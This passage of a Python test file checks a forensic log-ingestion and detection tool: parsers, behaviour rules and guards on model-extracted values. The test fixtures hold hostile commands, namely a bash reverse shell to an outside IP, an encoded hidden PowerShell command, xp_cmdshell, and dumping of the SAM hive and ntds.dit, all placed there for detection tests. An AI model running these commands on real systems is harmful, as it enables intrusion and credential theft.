        self.assertEqual("", names(action="created", service_name="checkout", path="/api/orders"), "a microservice")
        task = lambda **k: names(action="scheduled task created", task_name="\\Updater", user="ann", **k)  # noqa: E731
        self.assertIn("Task", task(command="powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"))
        self.assertEqual("", task(command="C:\\Program Files\\Example\\update.exe", arguments="/quiet"))
        member = lambda group: names(action="user added to group", actor="ann", target="bob", group=group)  # noqa: E731
        self.assertIn("Administrator Group", member("EXAMPLE\\Domain Admins"))
        self.assertEqual("", member("Sales Team"))
        said = lambda sql, **k: names(user="app", client="10.0.0.5", database="shop", statement=sql, **k)  # noqa: E731
        for sql in ("EXEC xp_cmdshell 'whoami'", "COPY t FROM PROGRAM 'id'"):
            self.assertTrue(said(sql), sql)
        self.assertEqual("", said("SELECT name, price FROM items WHERE id = 7"))
        self.assertEqual("", said("INSERT INTO notes VALUES ('exec xp_cmdshell is off')"), "a text in a value")

    def test_the_person_of_a_group_change_is_not_the_group(self):
        base = {"TimeCreated": "2026-12-20T10:00:01Z", "Computer": "dc01", "Channel": "Security", "TargetUserName": "Domain Admins", "MemberName": "CN=bob,DC=example,DC=com"}
        who = lambda **k: [n.get("user") for n in _told([{**base, **k}] * 2)]  # noqa: E731
        self.assertEqual(who(EventID=4728, SubjectUserName="ann"), ["ann", "ann"])
        self.assertEqual(who(EventID="4728", SubjectUserName="ann"), ["ann", "ann"], "a CSV has only texts")
        self.assertEqual(who(EventID=4728), [None, None])
        self.assertEqual(who(EventID=4624, TargetUserName="bob", SubjectUserName="WS01$"), ["bob", "bob"])

    def test_records_read_in_number_order(self):
        def calls(ids):
            return [f'203.0.113.9 - - [20/Dec/2026:10:{i // 6:02}:{i % 6 * 10:02} +0000] "GET /v1/customers/{n} HTTP/1.1" 200 410 "-" "python-requests/2.32"' for i, n in enumerate(ids)]
        self.assertIn("behaviour: web-bulk-read", _loud(_told(calls(range(1000, 1030)))))
        shop = [c.replace("/v1/customers/", "/item/").replace("python-requests/2.32", "Mozilla/5.0 (Windows NT 10.0)") for c in calls(range(1000, 1030))]
        self.assertNotIn("behaviour: web-bulk-read", _loud(_told(shop)))
        self.assertNotIn("behaviour: web-bulk-read", _loud(_told(calls([n * 37 % 1009 for n in range(1, 31)]))))
        self.assertNotIn("behaviour: web-bulk-read", _loud(_told(calls(range(0, 300, 10)))))

    def test_one_client_calls_one_page_very_many_times(self):
        def calls(ip, n, seconds, agent="Mozilla/5.0 (X11; Linux x86_64)", page="/api/confirm"):
            return [f'{ip} - - [20/Dec/2026:10:{(s := i * seconds // n) // 60:02}:{s % 60:02} +0000] "POST {page} HTTP/1.1" 200 145 "-" "{agent}"' for i in range(n)]
        others = [c for k in range(5) for c in calls(f"198.51.100.{k}", 300, 3000)]
        found = [n for n in _told(calls("203.0.113.9", 21000, 3000) + others) if "behaviour: web-flood" in (n.get("detected_by") or [])]
        self.assertEqual([("203.0.113.9", "medium")], [(n["src_ip"], n["severity"]) for n in found])
        self.assertIn("The next client called it 300 times", found[0]["message"])
        for what, rows in (("a page that all clients call often", calls("203.0.113.9", 21000, 3000) + calls("198.51.100.1", 2000, 3000)),
                           ("a server inside", calls("10.0.0.9", 21000, 3000) + others),
                           ("a monitor", calls("203.0.113.9", 21000, 3000, "UptimeRobot/2.0") + others),
                           ("a busy page of a normal program", calls("203.0.113.9", 3000, 3000) + others)):
            self.assertNotIn("behaviour: web-flood", {d for n in _told(rows) for d in n.get("detected_by") or []}, what)

    def test_new_addresses_go_on_after_a_block(self):
        name = "Mozilla/5.0 (X11; Linux x86_64) Chrome/131.0"
        def calls(ip, n, hour, status=200, agent=name):
            return [f'{ip} - - [20/Dec/2026:{hour}:{i // 60:02}:{i % 60:02} +0000] "POST /api/confirm HTTP/1.1" {status} 145 "-" "{agent}"' for i in range(n)]
        usual = calls("198.51.100.1", 30, "06", agent="Mozilla/5.0 (Windows NT 10.0)")
        block = calls("203.0.113.9", 300, 10) + calls("203.0.113.9", 150, 11, 429)
        new = [c for k in range(4) for c in calls(f"192.0.2.{k}", 40, 12)]
        rule = "behaviour: web-block-evaded"
        found = [n for n in _told(usual + block + new) if rule in (n.get("detected_by") or [])]
        self.assertEqual([("203.0.113.9", 4)], [(n["src_ip"], len(n["ips"])) for n in found])
        self.assertIn(rule, {d for n in _told(calls("203.0.113.9", 150, 11, 429) + new) for d in n.get("detected_by") or []}, "the log begins with the block")
        people = [c for k in range(4) for i in range(40) for c in (calls(f"192.0.2.{k}", 40, 12)[i], calls(f"192.0.2.{k}", 40, 12)[i].replace("POST /api/confirm", f"GET /img/{i}.png"))]
        for what, rows in (("a usual browser", usual + [c for k in range(3) for c in calls(f"198.51.100.{k + 10}", 5, "07")] + block + new),
                           ("people with a browser", block + people),
                           ("an app", [c.replace(name, "shop/3.1 okhttp/4.12") for c in block + new]),
                           ("no block", usual + calls("203.0.113.9", 450, 10) + new),
                           ("other browsers", usual + block + [c.replace("Linux", f"Linux {k}") for k in range(4) for c in calls(f"192.0.2.{k}", 40, 12)])):
            self.assertNotIn(rule, {d for n in _told(rows) for d in n.get("detected_by") or []}, what)

    def test_the_records_of_a_program_read_one_after_the_other(self):
        def asks(ids, step=5, word="Incoming request: "):
            return [f"[26/12/20@{10 + i * step // 3600}:{i * step // 60 % 60:02}:{i * step % 60:02}.000+0000] P-1 T-1 1 4GL APPL           {word}/api/model/customer/get/{n}" for i, n in enumerate(ids)]
        walk = [x for n in range(1, 41) for x in (n, 700 + n * 37 % 91)]           # others work at the same time
        rule = "behaviour: record-walk"
        found = [n for n in _over_all(asks(walk)) if rule in (n.get("detected_by") or [])]
        self.assertEqual(["/api/model/customer/get/"], [n["url"] for n in found])
        self.assertIn("1 to 40", found[0]["message"])
        self.assertTrue(found[0]["ts"].startswith("2026-12-20T10:00"), found[0]["ts"])
        for what, rows in (("new records, opened when they exist", asks(range(5000, 5060))), ("work of a person", asks([n * 37 % 101 for n in range(60)])),
                           ("files", asks(range(1, 60), word="open /proc")), ("one each hour", asks(range(1, 41), step=1200))):
            self.assertNotIn(rule, {d for n in _over_all(rows) for d in n.get("detected_by") or []}, what)


class UnknownTables(unittest.TestCase):
    """Data of a business system: no time, user or address column that a rule knows (2026-12-30)."""
    HEAD = "Belegnummer,Angelegt von,Material,Menge,Preis,Menge"
    ROWS = [f"45000000{i:02d},A{i % 3},AA-R0{i % 4},{100 + i},5.{i:02d},EA" for i in range(20)] + ["4500000099,A2,AA-R03,490700,4.52,KG"]

    def read(self, head):
        return X._read_piece("c", "r", "\n".join([head, *self.ROWS]), lambda *a: None, use_model=False)

    def test_columns_that_nobody_knows_stay_columns(self):
        rows, summary = self.read(self.HEAD)
        self.assertEqual((summary["format"], len(rows)), ("csv", 21))
        self.assertEqual(rows[-1]["raw"]["Menge"], "490700")
        self.assertEqual(rows[-1]["raw"]["Menge (2)"], "KG")          # the same name twice

    def test_a_table_in_a_package_is_read_as_a_table(self):
        from services.fusion import file_types
        table = "Beleg,Position,Werk,Menge,Preis\n" + "".join(f"{i},10,AA,{i + 4},5.2\n" for i in range(1, 9))
        letter = "Dear all, as agreed, we meet on Monday, not Tuesday.\nBring the list, the 2 keys, and the plan, please.\n"
        for text, kind in ((table, "log"), (letter, "text")):
            raw = text.encode()
            self.assertEqual(file_types.identify("x/a.csv", len(raw), raw)["type"], kind)

    def test_names_with_commas_colons_or_no_name(self):
        head = 'Belegnummer,"Preis: fest, je Stück",,Menge?,Auftr.art,Werk'
        lines = [f"45000000{i:02d},5.{i:02d},,{i + 7},A{i % 3},AA" for i in range(9)]
        rows, summary = X._read_piece("c", "r", "\n".join([head, *lines]), lambda *a: None, use_model=False)
        self.assertEqual((summary["format"], len(rows)), ("csv", 9))
        self.assertEqual(rows[1]["raw"]["Preis: fest, je Stück"], "5.01")

    def test_a_log_with_commas_is_no_table(self):
        lines = [f"started,job,{i},ok,done" for i in range(20)]
        _rows, summary = X._read_piece("c", "r", "\n".join(lines), lambda *a: None, use_model=False)
        self.assertNotEqual(summary.get("via"), "parser")

    def test_the_table_tool_finds_the_odd_value(self):
        rows, _ = self.read(self.HEAD)
        with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as f:
            f.write('{\n"External.forensic": [\n' + ",\n".join(json.dumps({"n": r["n"], "raw": {**r["raw"], "_file": "EKPO.csv"}}) for r in rows) + "\n]}\n")
        from services.fusion import store
        with unittest.mock.patch.object(X, "_attached", lambda c: [("r", {"file_name": "erp.zip", "inside": 1, "files": [{"file": "EKPO.csv"}]})]), \
                unittest.mock.patch.object(store, "_raw_results_path", lambda *a: f.name):
            head = X.table("c", "EKPO.csv")
            self.assertEqual(next(c for c in head["columns"] if c["name"] == "Menge")["highest"], 490700)
            by = X.table("c", "EKPO.csv", by="Material", value="Menge", sort="spread")
            self.assertEqual(by["table"][0][0], "AA-R03")
            top = X.table("c", "ekpo.csv", value="Menge", columns=["Belegnummer", "Angelegt von"], where={"Material": "aa-r03"})
            self.assertEqual(top["table"][0], ["4500000099", "A2"])
            self.assertIn("error", X.table("c", "nothing.csv"))
        os.unlink(f.name)


class SignInExport(unittest.TestCase):
    """The sign-in table that the Azure portal gives as a CSV: a country was a machine, a service of Azure a web site,
    and each right of an application (mail.send) a domain. The file was called "Proxy / DNS"."""

    def test_the_portal_csv(self):
        head = "TimeGenerated [UTC],IPAddress,OperationName,Category,ResultType,Resource,Location,AppDisplayName,UserPrincipalName,AuthenticationProcessingDetails"
        text = "\n".join([head] + [f'"6/15/2026, 3:5{i}:19.200 PM",198.51.100.{i},Sign-in activity,SignInLogs,0,Microsoft.aadiam,{c},Office,ann@example.org,'
                                   '"[{""key"":""Oauth Scope Info"",""value"":""[\'Mail.Send\',\'User.Read.All\',\'Files.ReadWrite\']""}]"' for i, c in enumerate(("US", "DE", "US"))])
        rows = X.read(text)[1]
        out = X.normalize(rows, X.detect_columns(rows))
        self.assertEqual("idp", X.guess_type(out))
        for r in out:
            self.assertEqual((None, None, None), tuple(r["n"].get(k) for k in ("host", "domain", "domains")))
            self.assertEqual("ann@example.org", r["n"]["user"])

    def test_a_service_of_azure_is_no_site_and_no_machine(self):
        """".network" is a real ending: MICROSOFT.NETWORK made the column one of web sites, and MICROSOFT.KEYVAULT the machine "MICROSOFT"."""
        rows = X.read("\n".join(json.dumps({"TimeGenerated": f"2026-12-06T10:0{i}:00Z", "ResourceProvider": p, "CallerIPAddress": f"198.51.100.{i}", "OperationName": "SecretGet"})
                                for i, p in enumerate(("MICROSOFT.NETWORK", "MICROSOFT.NETWORK", "MICROSOFT.NETWORK", "MICROSOFT.NETWORK", "MICROSOFT.KEYVAULT"))))[1]
        for r in X.normalize(rows, X.detect_columns(rows)):
            self.assertEqual((None, None), (r["n"].get("domain"), r["n"].get("host")))

    def test_a_log_with_fixed_columns_says_what_it_is(self):
        """A sign-in log was "Firewall", so the case seemed to have a firewall log, and the audit log of Kubernetes was "Logs"."""
        who = {"UserPrincipalName": "ann@example.org", "UserId": "ann@example.org"}
        for want, row in (
                ("idp", {"Type": "SigninLogs", "Category": "SignInLogs", **who, "IPAddress": "203.0.113.9", "GlobalSecureAccessIpAddress": "198.51.100.4", "ResultType": "0"}),
                ("idp", {"createdDateTime": "2026-12-06T10:00:00Z", "userPrincipalName": "ann@example.org", "conditionalAccessStatus": "success", "ipAddress": "203.0.113.9", "url": "https://x.example.org"}),
                ("idp", {"Category": "RoleManagement", "OperationName": "Add member to role", "InitiatedBy": {"user": {"userPrincipalName": "ann@example.org"}}, "TargetResources": [{"id": "1"}]}),
                ("cloud", {"AuditId": "1", "Verb": "create", "RequestUri": "/api/v1/pods", "User": {"username": "ann"}, "SourceIps": ["203.0.113.9"]}),
                ("cloud", {"Workload": "SharePoint", "Operation": "FileDownloaded", "RecordType": 6, **who, "ClientIP": "203.0.113.9", "SiteUrl": "https://shop.example.org/sites/x"}),
                ("cloud", {"RequestUri": "https://graph.microsoft.com/v1.0/users", "RequestMethod": "GET", **who, "IPAddress": "203.0.113.9"}),
                ("proxy", {"url": "https://shop.example.org/a", "user": "ann", "src_ip": "203.0.113.9", "category": "News"}),
                ("firewall", {"src_ip": "203.0.113.9", "dst_ip": "198.51.100.4", "action": "deny", "type": "traffic"})):
            rows = X.read("\n".join(json.dumps({"TimeGenerated": f"2026-12-06T10:0{i}:00Z", **row}) for i in range(3)))[1]
            self.assertEqual(want, X.guess_type(X.normalize(rows, X.detect_columns(rows))), row)

    def test_the_person_of_a_vault_is_named(self):
        """The log has a column for each kind of name. The common one was the account, and a secret that a person read named nobody."""
        long = "identity_claim_http_schemas_xmlsoap_org_ws_2005_05_identity_claims_upn_s"
        row = {"ResourceProvider": "MICROSOFT.KEYVAULT", "Category": "AuditEvent", "OperationName": "SecretGet", "ResultSignature": "OK", "id_s": "https://shop.vault.azure.net/secrets/db/1"}
        text = "\n".join(json.dumps({"TimeGenerated": f"2026-12-06T10:{i:02d}:00Z", "CallerIPAddress": "203.0.113.9", **row, **who}) for i, who in enumerate(
            [{long: "bob@example.org"}] * 5 + [{"identity_claim_upn_s": "ann@example.org"}, {"identity_claim_appid_g": "946b4736-345f-479c-916e-5b8d0b94aa17"}, {}]))
        with unittest.mock.patch.object(X._module, "_model", lambda *a: None):
            rows = X._read_piece("c", "r", text, lambda *a: None)[0]
        self.assertEqual(["ann@example.org", None, None], [r["n"].get("user") for r in list(rows)[-3:]])

    def test_an_api_group_of_kubernetes_is_no_site(self):
        """An API server that asks authentication.k8s.io every two minutes was "Beaconing"."""
        rows = X.read("\n".join(json.dumps({"requestReceivedTimestamp": f"2026-12-06T10:0{i}:00Z", "verb": "create", "sourceIPs": ["10.0.0.9"], "user": {"username": "ann"},
                                            "objectRef": {"apiGroup": "authentication.k8s.io", "resource": "tokenreviews"}}) for i in range(5)))[1]
        self.assertEqual({None}, {r["n"].get("domain") for r in X.normalize(rows, X.detect_columns(rows))})

    def test_a_site_ends_in_a_name_of_the_internet(self):
        for good in ("evil.example.org", "shop.co.uk", "a.b.xyz", "c2.top", "abcdefghij.onion", "files.zip.io"):
            self.assertEqual("domain", lib._classify(good), good)
        for bad in ("mail.send", "user.read.all", "microsoft.aadiam", "files.readwrite", "srv01.corp", "setup.zip", "java.lang.string"):
            self.assertIsNone(lib._classify(bad), bad)


class FreeText(unittest.TestCase):
    """Not recognized -> the case's model reads it, and nothing it says is kept
    unless the line it cites says it too. No model -> indicator lines."""

    def test_a_piece_of_a_path_is_no_account(self):
        """2026-12-28: "Windows Defender\\Definition Updates" was an account of eleven machines, and tied their
        updates into an attack."""
        for text in (r"TargetFilename: C:\ProgramData\Microsoft\Windows Defender\Definition Updates\{4F}\a.dll", r"C:\Users\a\AppData\Local\X\User Data\Last Version",
                     r"C:\Program Files\Vendor", r"C:\Program Files (x86)\Vendor", r"\\srv\d$\Year End\Finance", r"reg save HKLM\SAM", r"HKEY_LOCAL_MACHINE\Security",
                     r'{"uri":"/exec?c=db\u0026command=ls"}', r"ntdsutil copies NTDS\ntds.dit", r'tool --ca ca1.corp.example\Corp-Root-CA', r"req /config \"ca1.corp.example\Corp-Root-CA"):
            self.assertEqual(X.indicators(text)["users"], [], text)
        for text, want in ((r"CORP\ann CORP\bob", [r"CORP\ann", r"CORP\bob"]), (r"copy C:\t\x.txt CORP\bob", [r"CORP\bob"]), (r"icacls C:\data /grant CORP\bob:F", [r"CORP\bob"]),
                           (r"User: CORP\ann Host: CORP\bob", [r"CORP\ann", r"CORP\bob"]), (r"by CORP\bob at 10:00", [r"CORP\bob"]), (r"C:\a\b.exe ran as CORP\bob", [r"CORP\bob"])):
            self.assertEqual(X.indicators(text)["users"], want, text)

    def test_without_a_model_every_line_is_kept_with_its_indicators(self):
        rows = X.indicator_rows(FREE.splitlines())
        self.assertEqual([1, 2, 3], [r["raw"]["line"] for r in rows], "a line with no IP is kept for the rules")
        self.assertNotIn("ips", rows[1]["n"])
        self.assertEqual(["185.220.101.4"], rows[0]["n"]["ips"])
        self.assertEqual(["CORP\\jdoe"], rows[0]["n"]["users"])
        self.assertEqual("2026-10-01T10:00:01", rows[0]["n"]["ts"][:19])

    def _fake(self, answer, seen):
        def call(system, user):
            seen.append(user)
            return json.dumps(answer)
        return call

    def test_the_model_cannot_add_what_the_line_does_not_say(self):
        seen = []
        answer = [{"line": 1, "ts": "2026-10-01T10:00:01", "user": "CORP\\jdoe", "src_ip": "185.220.101.4",
                   "host": "DC01", "rule": "failed login", "severity": "high"},
                  {"line": 99, "user": "CORP\\jdoe"},
                  {"line": 2, "host": "WEB7"}]
        rows, st = X.llm_extract(FREE.splitlines(), call=self._fake(answer, seen))
        self.assertEqual(1, len(rows))
        n = rows[0]["n"]
        self.assertEqual(("CORP\\jdoe", "185.220.101.4"), (n["user"], n["src_ip"]))
        self.assertNotIn("host", n, "DC01 is not in the line")
        self.assertNotIn("severity", n, "the line states no severity")
        self.assertEqual("2026-10-01T10:00:01", n["ts"][:19])
        self.assertEqual((2, 1), (st["dropped"], st["values_dropped"]))
        self.assertTrue(seen[0].startswith("L1: "), "lines are numbered for citing")

    def test_the_time_comes_from_the_line_not_the_model(self):
        lines = ["Oct  1 10:05:07 web01 sshd[1]: Failed password for root from 185.220.101.4 port 1 ssh2"]
        call = lambda s, u: json.dumps([{"line": 1, "ts": "Oct 1 10:05:07", "user": "root",
                                         "src_ip": "185.220.101.4", "action": "Failed password"}])
        rows, _ = X.llm_extract(lines, call=call)
        self.assertTrue(rows[0]["n"]["ts"].endswith("-10-01T10:05:07"), rows[0]["n"])

    def test_masked_text_goes_out_and_answers_come_back_unmasked(self):
        from services.data_anonymizer import DataAnonymizer
        from services.fusion import investigate
        mask = DataAnonymizer()
        text = "2026-10-01 10:00:01 login failed for CORP\\jdoe from 10.20.30.40 on host DESKTOP-ABC123\n"
        seen = []

        def call(system, user):
            seen.append(user)
            # the model answers in the masked vocabulary it was shown: the words
            # after "for" and "from" in the line it got
            words = user.split()
            return json.dumps([{"line": 1, "user": words[words.index("for") + 1],
                                "src_ip": words[words.index("from") + 1]}])
        rows, _ = X.llm_extract(text.splitlines(), call=call, mask=mask,
                                revert=lambda o: investigate._revert_obj(o, mask))
        for secret in ("jdoe", "10.20.30.40", "DESKTOP-ABC123"):
            self.assertNotIn(secret, seen[0])
        self.assertEqual(("CORP\\jdoe", "10.20.30.40"), (rows[0]["n"]["user"], rows[0]["n"]["src_ip"]))


class IngestAndSearch(unittest.TestCase):
    """The run writes its rows where fusion and evidence drill-down read a run's
    rows; chat's logs() tool searches them, including rows not in the graph."""

    def setUp(self):
        from unittest import mock
        self.tmp = tempfile.mkdtemp()
        self.p = [mock.patch.object(X, "downloads_dir", lambda rid: os.path.join(self.tmp, rid))]
        for p in self.p:
            p.start()
        self.logs = []

    def tearDown(self):
        for p in self.p:
            p.stop()

    def _ingest(self, text, model=None, name="f.log"):
        from unittest import mock
        src = os.path.join(self.tmp, name)
        with open(src, "w") as f:
            f.write(text)
        with mock.patch.object(X, "_model", lambda *a: model):
            s = X.ingest("c", "external_log_1", src, "edr", lambda m, l="info": self.logs.append(m))
        with open(os.path.join(self.tmp, "external_log_1", "raw_results.json")) as f:
            return s, json.load(f)["External.edr"]

    def test_a_recognized_export_is_parsed(self):
        s, rows = self._ingest(DEFENDER)
        self.assertEqual(("parser", 2, 1), (s["via"], s["rows"], s["alerts"]))
        self.assertEqual("WS01", rows[0]["n"]["host"])
        self.assertEqual("mimi.exe", rows[0]["raw"]["FileName"], "the original row is kept for evidence")

    def test_the_type_can_be_left_to_the_reader(self):
        from unittest import mock
        src = os.path.join(self.tmp, "x.csv")
        with open(src, "w") as f:
            f.write(DEFENDER)
        with mock.patch.object(X, "_model", lambda *a: None):
            s = X.ingest("c", "external_log_1", src, "auto", lambda m, l="info": self.logs.append(m))
        self.assertEqual("edr", s["data_type"])
        with open(os.path.join(self.tmp, "external_log_1", "raw_results.json")) as f:
            self.assertIn("External.edr", json.load(f))
        self.assertIn("this looks like EDR data", self.logs)

    def test_a_pure_log_gets_its_detections_from_the_rules(self):
        """A plain auth.log: no product verdict anywhere. Sigma (the reverse shell)
        and the behaviour rules (the brute force) find what is in it."""
        lines = [f"Oct  1 10:0{5 + i // 8}:{i * 7 % 60:02d} web01 sshd[22]: Failed password for root from "
                 f"185.220.101.4 port {50000 + i} ssh2" for i in range(14)]
        lines.append("Oct  1 10:08:30 web01 sshd[23]: Accepted password for root from 185.220.101.4 port 1 ssh2")
        lines.append("Oct  1 10:09:00 web01 sudo: root : COMMAND=/bin/bash -i >& /dev/tcp/185.220.101.4/4444 0>&1")
        if not os.path.isdir("/opt/sigma-rules/rules"):
            self.skipTest("SigmaHQ rules not installed here")
        s, rows = self._ingest("\n".join(lines))
        alerts = [r["n"] for r in rows if r["n"].get("severity") in ("medium", "high", "critical")]
        by = {a["rule"]: a for a in alerts}
        self.assertIn("Brute force then success", by)
        self.assertTrue(any("sigma: " in d for a in alerts for d in a.get("detected_by", [])), alerts)
        self.assertEqual(1, s["behaviour"])
        self.assertGreaterEqual(s["sigma"]["rows_hit"], 1)

    def test_free_text_with_no_model_keeps_indicator_lines(self):
        s, rows = self._ingest(FREE)
        self.assertEqual(("indicators", 3), (s["via"], s["rows"]))

    def test_a_failing_model_still_keeps_the_file(self):
        def boom(system, user):
            raise RuntimeError("provider down")
        s, rows = self._ingest(FREE, model=(boom, None, None))
        self.assertEqual(("indicators", 3), (s["via"], s["rows"]))
        self.assertTrue(any("could not read them" in m for m in self.logs), self.logs)

    def test_the_model_reads_what_no_parser_understood(self):
        call = lambda system, user: json.dumps([{"line": 3, "user": "CORP\\jdoe", "src_ip": "185.220.101.4",
                                                 "rule": "accepted password"}])
        s, rows = self._ingest(FREE, model=(call, None, None))
        self.assertEqual(("llm", 1), (s["via"], s["rows"]))
        self.assertEqual(3, rows[0]["raw"]["line"])

    def test_chat_search_reads_the_rows(self):
        from unittest import mock
        self._ingest(DEFENDER)
        runs = [{"run_id": "external_log_1", "automation_type": "external_log",
                 "details": {"file_name": "alerts.csv", "data_type": "edr", "use_in_analysis": True}}]
        from services.fusion import store
        fp = os.path.join(self.tmp, "external_log_1", "raw_results.json")
        with mock.patch("services.workflow_service.get_automation_runs_by_case", lambda cid: runs), \
                mock.patch.object(store, "_raw_results_path", lambda rid, det: fp):
            r = X.search("c", "sekurlsa ws01")
            self.assertEqual((1, "alerts.csv", "WS01"), (r["total_matches"], r["files"][0], r["rows"][0]["host"]))
            from services.fusion import keys
            r = X.search("c", "ws01", lo=keys.to_utc_dt("2026-10-01T10:05:30Z"))
            self.assertEqual(1, r["total_matches"], "the time window applies")
            from services import raw_results
            self.assertTrue(raw_results.ensure_streamed(fp))         # what a fuse does to the file
            self.assertEqual(1, X.search("c", "sekurlsa ws01")["total_matches"], "still found after a fuse")
            r = X.search("c", "sekurlsa OR whoami", file="alerts")
            self.assertEqual(2, r["total_matches"], "one or the other")
            self.assertEqual(0, X.search("c", "ws01", file="other.log")["total_matches"], "only the file asked for")
            runs[0]["details"]["use_in_analysis"] = False
            self.assertEqual(0, X.search("c", "ws01")["total_matches"], "a switched-off log is not searched")

    def test_a_file_is_read_from_a_time_on_and_named_to_the_model(self):
        """The line that answers a question can be in a file that no rule marked (2026-12-30)."""
        from unittest import mock
        from services.fusion import keys, store
        rows = [{"n": {"ts": f"2026-12-17T03:0{m}:00", "message": t}, "raw": {"_file": f}} for m, f, t in (
            (1, "web/access.log", "GET /login 200"), (4, "api/app.log", "account created user=new1 by=boss"),
            (6, "api/app.log", "audit log deleted by user=new1"), (6, "web/access.log", "GET /x 200"))]
        rows += [{"n": {"ts": "2026-12-18T09:00:00", "message": "login ok user=new1"}, "raw": {"_file": "api/app.log"}}]
        X._write("external_log_1", {"External.forensic": rows})
        fp = os.path.join(self.tmp, "external_log_1", "raw_results.json")
        from services import raw_results
        raw_results.ensure_streamed(fp)
        note = os.path.join(self.tmp, "note.txt")
        with open(note, "w") as f:
            f.write("first\nthe server was sold\n")
        det = {"file_name": "shop.zip", "data_type": "forensic", "rows": 5, "alerts": 0, "first_ts": "2026-12-17T03:01:00",
               "last_ts": "2026-12-18T09:00:00", "inside": 2, "files": [{"file": "api/app.log", "rows": 3, "alerts": 0}]}
        case = {"case_files": [{"id": "a" * 12, "file_name": "note.txt", "kind": "text", "ai": True, "description": "what IT said"}]}
        with mock.patch("services.workflow_service.get_automation_runs_by_case",
                        lambda cid: [{"run_id": "external_log_1", "automation_type": "external_log", "details": det}]), \
                mock.patch.object(store, "_raw_results_path", lambda rid, d: fp), mock.patch.object(store, "get_case", lambda cid: case), \
                mock.patch("services.fusion.case_files.path_of", lambda cid, fid: note):
            self.assertEqual([("shop.zip", 5, 0), ("note.txt", None, None)], [(f["file"], f.get("rows"), f.get("detections")) for f in X.overview("c")])
            at = keys.to_utc_dt("2026-12-17T03:02:00Z")
            r = X.read_file("c", "app.log", at)
            self.assertEqual(["account created user=new1 by=boss", "audit log deleted by user=new1"], [x["text"] for x in r["rows"]])
            r = X.read_file("c", "app.log", at, limit=1)
            self.assertEqual((1, "2026-12-17T03:06:00"), (r["shown"], r["go_on_from"]))
            r = X.read_file("c", "app.log", keys.to_utc_dt("2026-12-17T04:00:00Z"))
            self.assertIn("2026-12-18T09:00:00", r["note"], "the next row is named")
            self.assertEqual(3, X.read_file("c", "shop.zip", at)["shown"], "the whole attachment")
            self.assertEqual([{"line": 2, "text": "the server was sold"}], X.read_file("c", "note.txt", contains="sold")["rows"])
            self.assertIn("shop.zip", X.read_file("c", "nothing.log", at)["files"])


ENDPOINT = "asset:endpoint:C.1"


def _fuse(external_rows, data_type="edr"):
    ext = map_external({X.artifact_name(data_type): external_rows}, run_id="external_log_1",
                       data_type=data_type, label="export.csv")
    endpoint = ([schema.Entity(id=ENDPOINT, type="asset", label="WS01", attrs={"hostname": "WS01"},
                               sources=["velociraptor"]),
                 schema.Entity(id="ioc:ip:185.220.101.4", type="ioc", label="185.220.101.4",
                               attrs={"_assets": [ENDPOINT], "ioc_kind": "ip"}, sources=["velociraptor"])], [])
    return correlate.assemble("c", [endpoint, ext], ["r1", "external_log_1"])


class Fusion(unittest.TestCase):

    def test_a_vendor_alert_is_a_finding_on_the_case_host(self):
        _, m, rows = _read(DEFENDER)
        g = _fuse(rows)
        f = [f for f in g.findings if "Credential dumping" in f.title]
        self.assertEqual(1, len(f), [x.title for x in g.findings])
        self.assertEqual([ENDPOINT], f[0].asset_ids, "WS01 in the log is the case's WS01")
        self.assertEqual("high", f[0].severity)
        self.assertFalse([x for x in g.findings if "Recon" in x.title], "a Low row is not an alert")
        self.assertIn("ioc:hash:" + "a" * 64, g.entities, "the alert's hash stays (the alert is about it)")

    def test_only_what_meets_the_case_stays(self):
        rows = [{"n": {"ts": "2026-10-01T10:00:00", "src_ip": "10.0.0.5", "dst_ip": f"185.220.{i}.9"}, "raw": {}}
                for i in range(1, 60)]
        rows.append({"n": {"ts": "2026-10-01T10:00:00", "src_ip": "10.0.0.5", "dst_ip": "185.220.101.4"},
                     "raw": {}})
        g = _fuse(rows, "firewall")
        ioc = g.entities.get("ioc:ip:185.220.101.4")
        self.assertIsNotNone(ioc)
        self.assertEqual({"velociraptor", "external"}, set(ioc.sources), "seen by both: one node")
        self.assertEqual([ENDPOINT], ioc.attrs["_assets"], "the firewall is not a second host")
        self.assertNotIn("ioc:ip:185.220.7.9", g.entities, "only in the log: searchable, not a node")
        self.assertFalse([e for e in g.entities if e.startswith("asset:log_source:")],
                         "a log source with nothing left on it is not shown as a host")
        self.assertFalse([f for f in g.findings if f.kind == "cross_host"])

    def test_an_alert_naming_no_host_sits_on_the_log_source(self):
        rows = [{"n": {"ts": "2026-10-01T10:00:00", "user": "jdoe@corp.com", "src_ip": "185.220.101.4",
                       "rule": "Impossible travel", "severity": "high"}, "raw": {}}]
        g = _fuse(rows, "idp")
        f = [f for f in g.findings if "Impossible travel" in f.title]
        self.assertEqual(["asset:log_source:external_log_1"], f[0].asset_ids)
        self.assertIn("account:domain:corp\\jdoe", g.entities)


class WebLogsWithoutTheirHeader(unittest.TestCase):
    """A piece of a log file, or a search export: the line that names the columns is not in it."""

    def test_each_product_is_named_and_read(self):
        ask = "/autodiscover/autodiscover.json"
        for form, line, want in (
            ("iis-all-fields", f"2026-10-03 17:58:25 W3SVC1 mail01 10.0.1.15 POST {ask} a=1 443 - 203.0.113.9 HTTP/1.1 python-requests/2.25.0 c=1 - mail.example.com 200 0 0 996 1788 270 - x/y on",
             ("203.0.113.9", ask, "POST", "200")),
            ("iis-default-fields", f"2026-10-03 17:58:25 10.0.1.15 GET {ask} - 443 - 203.0.113.9 Mozilla/5.0+(Windows+NT+10.0) - 404 0 0 12", ("203.0.113.9", ask, "GET", "404")),
            ("cloudfront-standard", "\t".join(["2026-10-03", "17:58:25", "FRA50-P5", "921", "203.0.113.9", "GET", "d1.cloudfront.net", ask, "200", "-", "curl/8.0", "-", "-", "Miss",
             "id==", "www.example.com", "https", "232", "0.276", "-", "TLSv1.3", "AES", "Miss", "HTTP/1.1", "-", "-", "57232", "0.276", "Miss", "text/html", "527", "-", "-"]),
             ("203.0.113.9", ask, "GET", "200")),
            ("envoy-access", f'[2026-10-03T17:58:25.541Z] "POST {ask} HTTP/1.1" 200 - 6 63 7 - "203.0.113.9" "curl/8.0" "id-1" "10.0.0.1:8443" "127.0.0.1:8080"', ("203.0.113.9", ask, "POST", "200")),
        ):
            with self.subTest(form):
                rows, summary = X._read_piece("c", "r", "\n".join([line] * 4), lambda *a, **k: None, use_model=False)
                n = rows[0]["n"]
                self.assertEqual((form, want), (summary["format"], tuple(n.get(k) for k in ("src_ip", "url", "http_method", "http_status"))))
